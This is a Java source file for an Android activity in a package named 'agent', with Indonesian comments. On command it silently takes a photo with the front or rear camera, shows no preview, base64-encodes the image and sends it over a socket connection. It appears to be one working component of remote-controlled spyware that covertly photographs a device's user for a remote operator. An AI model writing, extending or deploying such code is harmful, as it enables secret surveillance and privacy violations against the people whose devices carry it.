package com.ezax.agent;

import android.Manifest;
import android.app.Activity;
import android.content.Context;
import android.content.pm.PackageManager;
import android.graphics.ImageFormat;
import android.hardware.camera2.CameraAccessException;
import android.hardware.camera2.CameraCaptureSession;
import android.hardware.camera2.CameraCharacteristics;
import android.hardware.camera2.CameraDevice;
import android.hardware.camera2.CameraManager;
import android.hardware.camera2.CaptureRequest;
import android.media.Image;
import android.media.ImageReader;
import android.os.Bundle;
import android.os.Handler;
import android.os.HandlerThread;
import android.util.Base64;
import android.util.Log;
import android.view.Surface;
import androidx.annotation.NonNull;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;
import org.json.JSONObject;
import java.nio.ByteBuffer;
import java.util.Arrays;

public class CameraActivity extends Activity {
    private static final String TAG = "JXR_CAM";
    private static final int PERMISSION_REQUEST_CODE = 200;

    private CameraManager manager;
    private String cameraId;
    private CameraDevice cameraDevice;
    private CameraCaptureSession captureSession;
    private ImageReader imageReader;
    private Handler backgroundHandler;
    private HandlerThread backgroundThread;
    private boolean isFront = false;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        isFront = getIntent().getBooleanExtra("FRONT", false);

        backgroundThread = new HandlerThread("CameraBackground");
        backgroundThread.start();
        backgroundHandler = new Handler(backgroundThread.getLooper());

        manager = (CameraManager) getSystemService(Context.CAMERA_SERVICE);

        // Cek izin runtime dulu
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
            ActivityCompat.requestPermissions(this, new String[]{Manifest.permission.CAMERA}, PERMISSION_REQUEST_CODE);
        } else {
            setupCamera();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, @NonNull String[] permissions, @NonNull int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERMISSION_REQUEST_CODE) {
            if (grantResults.length > 0 && grantResults[0] == PackageManager.PERMISSION_GRANTED) {
                setupCamera();
            } else {
                Log.e(TAG, "Izin kamera ditolak user");
                finish();
            }
        }
    }

    private void setupCamera() {
        try {
            for (String id : manager.getCameraIdList()) {
                CameraCharacteristics chars = manager.getCameraCharacteristics(id);
                Integer facing = chars.get(CameraCharacteristics.LENS_FACING);
                if (facing != null && ((isFront && facing == CameraCharacteristics.LENS_FACING_FRONT) || 
                    (!isFront && facing == CameraCharacteristics.LENS_FACING_BACK))) {
                    cameraId = id; break;
                }
            }
            if (cameraId != null) {
                takePicture();
            } else {
                Log.e(TAG, "Kamera tidak ditemukan (depan/belakang)");
                finish();
            }
        } catch (Exception e) {
            Log.e(TAG, "Gagal setup kamera", e);
            finish();
        }
    }

    private void takePicture() {
        try {
            if (ActivityCompat.checkSelfPermission(this, Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
                finish(); return;
            }
            
            // Resolusi kecil dulu biar cepet dan gak memberatkan payload base64
            imageReader = ImageReader.newInstance(640, 480, ImageFormat.JPEG, 1);
            
            imageReader.setOnImageAvailableListener(reader -> {
                Image image = reader.acquireLatestImage();
                if (image != null) {
                    ByteBuffer buffer = image.getPlanes()[0].getBuffer();
                    byte[] bytes = new byte[buffer.remaining()];
                    buffer.get(bytes);
                    image.close();
                    
                    String encoded = Base64.encodeToString(bytes, Base64.NO_WRAP);
                    try {
                        JSONObject data = new JSONObject();
                        data.put("base64", encoded);
                        data.put("posisi", isFront ? "depan" : "belakang");
                        SocketManager.emitFoto(data);
                    } catch (Exception e) { Log.e(TAG, "Gagal emit foto", e); }
                    
                    closeCamera();
                    finish();
                }
            }, backgroundHandler);

            manager.openCamera(cameraId, new CameraDevice.StateCallback() {
                @Override
                public void onOpened(@NonNull CameraDevice camera) {
                    cameraDevice = camera;
                    try {
                        Surface surface = imageReader.getSurface();
                        CaptureRequest.Builder builder = cameraDevice.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE);
                        builder.addTarget(surface);
                        
                        // Tambah Autofocus biar gambar gak blur
                        builder.set(CaptureRequest.CONTROL_AF_MODE, CaptureRequest.CONTROL_AF_MODE_CONTINUOUS_PICTURE);
                        
                        cameraDevice.createCaptureSession(Arrays.asList(surface), new CameraCaptureSession.StateCallback() {
                            @Override
                            public void onConfigured(@NonNull CameraCaptureSession session) {
                                captureSession = session;
                                try {
                                    captureSession.capture(builder.build(), null, backgroundHandler);
                                } catch (Exception e) { 
                                    Log.e(TAG, "Gagal capture", e);
                                    closeCamera(); finish(); 
                                }
                            }
                            @Override
                            public void onConfigureFailed(@NonNull CameraCaptureSession session) { 
                                Log.e(TAG, "Config session gagal");
                                closeCamera(); finish(); 
                            }
                        }, backgroundHandler);
                    } catch (Exception e) { 
                        Log.e(TAG, "Gagal buat session", e);
                        closeCamera(); finish(); 
                    }
                }
                @Override
                public void onDisconnected(@NonNull CameraDevice camera) { 
                    camera.close(); 
                }
                @Override
                public void onError(@NonNull CameraDevice camera, int error) { 
                    Log.e(TAG, "Camera error: " + error);
                    camera.close(); finish(); 
                }
            }, backgroundHandler);
            
        } catch (Exception e) { 
            Log.e(TAG, "Gagal ambil foto", e); 
            closeCamera(); finish(); 
        }
    }

    private void closeCamera() {
        if (captureSession != null) {
            captureSession.close();
            captureSession = null;
        }
        if (cameraDevice != null) {
            cameraDevice.close();
            cameraDevice = null;
        }
        if (imageReader != null) {
            imageReader.close();
            imageReader = null;
        }
    }

    @Override
    protected void onDestroy() {
        closeCamera();
        if (backgroundThread != null) backgroundThread.quitSafely();
        super.onDestroy();
    }
}
